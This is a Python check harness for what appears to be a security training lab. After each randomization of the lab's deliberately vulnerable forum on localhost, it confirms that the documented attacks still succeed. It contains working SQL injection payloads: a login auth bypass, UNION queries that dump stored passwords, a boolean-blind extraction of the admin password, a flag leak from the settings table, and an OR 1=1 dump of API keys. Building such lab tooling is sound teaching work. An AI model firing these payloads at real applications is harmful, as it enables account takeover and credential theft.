#!/usr/bin/env python3
"""Cardinal randomizer safety net (M5).

After a reshuffle, confirm every documented attack STILL works against the new
instance -- i.e. still recovers the new secret under the new names -- so
randomization can never silently break a vulnerability.

It reuses the manifest as the answer key: it reads the current names from
/shared/schema.json, drives each attack family against the live forum using
those names, and checks the recovered value against the manifest's `secrets`.
Each check is tagged easy/medium/hard; a failure is flagged and the process
exits non-zero (so randomize.sh can warn the instructor).

This is a check harness, not an attack tool against third parties: it exercises
the lab's own forum on localhost.

Usage:
  ./safety_net.py                       # uses /shared/schema.json, http://localhost:8081
  CARDINAL_BASE_URL=http://host:8081 ./safety_net.py
"""
import http.cookiejar
import json
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

HERE = os.path.dirname(os.path.abspath(__file__))
_REPO_SHARED = os.path.join(HERE, "..", "shared")
MANIFEST = os.environ.get("CARDINAL_MANIFEST") or (
    os.path.normpath(os.path.join(_REPO_SHARED, "schema.json"))
    if os.path.isdir(_REPO_SHARED) else "/shared/schema.json")
BASE = os.environ.get("CARDINAL_BASE_URL", "http://localhost:8081").rstrip("/")


def _opener():
    return urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))


def _get(opener, path):
    try:
        return opener.open(urllib.request.Request(BASE + path), timeout=20).read().decode(
            "utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.read().decode("utf-8", "replace")
    except Exception as e:  # noqa: BLE001
        return "ERR:" + str(e)


def _post(opener, path, data):
    try:
        req = urllib.request.Request(BASE + path, data=urllib.parse.urlencode(data).encode())
        return opener.open(req, timeout=20).read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.read().decode("utf-8", "replace")
    except Exception as e:  # noqa: BLE001
        return "ERR:" + str(e)


def _q(**kw):
    return "?" + urllib.parse.urlencode(kw)


def run(manifest):
    T = manifest["tables"]
    S = manifest["secrets"]
    qt = T["questions"]["name"]
    ut, un = T["users"]["name"], T["users"]["cols"]["username"]
    ct, pw = T["credentials"]["name"], T["credentials"]["cols"]["password"]
    creds = S["credentials"]["by_username"]
    pwset = set(creds.values())
    admin = manifest.get("admin_user")
    admin_pw = creds.get(admin)
    sett = S["settings"]
    flag = sett["flag"]
    api_vals = set(S.get("api_keys", {}).get("values", []))
    a_user = next(iter(creds))                     # a known account for login
    a_pw = creds[a_user]

    def any_pw_in(h):
        return any(p in h for p in pwset)

    checks = []

    def add(name, difficulty, ok, detail=""):
        checks.append((name, difficulty, bool(ok), detail))

    # --- sanity ---
    add("benign search returns results", "-",
        "/questions/" in _get(_opener(), "/search" + _q(q="SQL")))

    # --- login auth-bypass ---
    o = _opener()
    add("login auth-bypass", "easy",
        "/logout" in _post(o, "/login", {"username": "' OR '1'='1' -- ", "password": "x"}))

    # --- UNION -> credentials ---
    p = ("zzz' UNION SELECT u.id,u.%s,c.%s,4,5,6,7 FROM %s u JOIN %s c "
         "ON c.user_id=u.id-- -" % (un, pw, ut, ct))
    add("UNION -> credentials", "easy", any_pw_in(_get(_opener(), "/search" + _q(q=p))))

    # --- numeric-id UNION ---
    p = "0 UNION SELECT user_id,%s,3,4,5,6,7 FROM %s-- -" % (pw, ct)
    add("numeric-id UNION -> credentials", "easy", any_pw_in(_get(_opener(), "/search" + _q(id=p))))

    # --- boolean-blind oracle on the admin password ---
    if admin and admin_pw:
        hexu = "".join("%02x" % b for b in admin.encode())

        def blind(ch):
            pay = ("SQL%%' AND (SELECT SUBSTRING(%s,1,1) FROM %s WHERE user_id="
                   "(SELECT id FROM %s WHERE %s=0x%s))=0x%02x-- -"
                   % (pw, ct, ut, un, hexu, ord(ch)))
            return _get(_opener(), "/search" + _q(q=pay)).count("/questions/")
        wrong = "~" if admin_pw[0] != "~" else "q"
        add("boolean-blind oracle (admin pw)", "hard", blind(admin_pw[0]) > blind(wrong))
    else:
        add("boolean-blind oracle (admin pw)", "hard", False, "no admin secret in manifest")

    # --- stored procedure ---
    add("stored-proc search path", "medium",
        "/questions/" in _get(_opener(), "/search" + _q(q="SQL", impl="proc")))

    # --- settings lookup -> flag ---
    p = "x' UNION SELECT %s,%s FROM %s-- -" % (sett["name_col"], sett["value_col"], sett["table"])
    add("config lookup -> flag", "medium", flag in _get(_opener(), "/config" + _q(key=p)))

    # --- tag search UNION -> credentials ---
    p = "zzz' UNION SELECT 1,c.%s,'x',9 FROM %s c-- -" % (pw, ct)
    add("tag search UNION -> credentials", "medium", any_pw_in(_get(_opener(), "/tags" + _q(q=p))))

    # --- tag filter numeric JOIN -> credentials ---
    p = "0 UNION SELECT c.user_id,c.%s,3,4,5,6,7 FROM %s c-- -" % (pw, ct)
    add("tag_id numeric JOIN -> credentials", "medium",
        any_pw_in(_get(_opener(), "/tags/x" + _q(id=p))))

    # --- api-keys label bypass (dump all keys) ---
    if api_vals:
        o = _opener()
        _post(o, "/login", {"username": a_user, "password": a_pw})      # a real login
        h = _get(o, "/keys" + _q(label="' OR 1=1-- -"))
        add("api-keys label bypass -> all keys", "medium", any(v in h for v in api_vals))
    else:
        add("api-keys label bypass -> all keys", "medium", False, "no api_key secret in manifest")

    return checks


def main():
    try:
        with open(MANIFEST) as fh:
            manifest = json.load(fh)
    except Exception as e:  # noqa: BLE001
        sys.stderr.write("safety-net: no manifest at %s (%s). Randomize first.\n" % (MANIFEST, e))
        return 2
    if "secrets" not in manifest:
        sys.stderr.write("safety-net: manifest has no answer key (secrets). Is this a randomized instance?\n")
        return 2

    checks = run(manifest)
    width = max(len(n) for n, *_ in checks)
    attack_checks = [c for c in checks if c[1] != "-"]
    passed = sum(1 for _, _, ok, _ in attack_checks if ok)

    print("Cardinal safety net  (seed %s, %s)" % (manifest.get("seed"), BASE))
    print("-" * (width + 24))
    for name, diff, ok, detail in checks:
        tag = "" if diff == "-" else "[%s] " % diff
        line = "  %s %-*s  %s" % ("PASS" if ok else "FAIL", width, name, tag)
        if detail:
            line += " (%s)" % detail
        print(line)
    print("-" * (width + 24))
    print("%d/%d attacks still land on this instance." % (passed, len(attack_checks)))

    broken = [n for n, d, ok, _ in attack_checks if not ok]
    if broken:
        sys.stderr.write("safety-net: FAILED — randomization broke: %s\n" % ", ".join(broken))
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
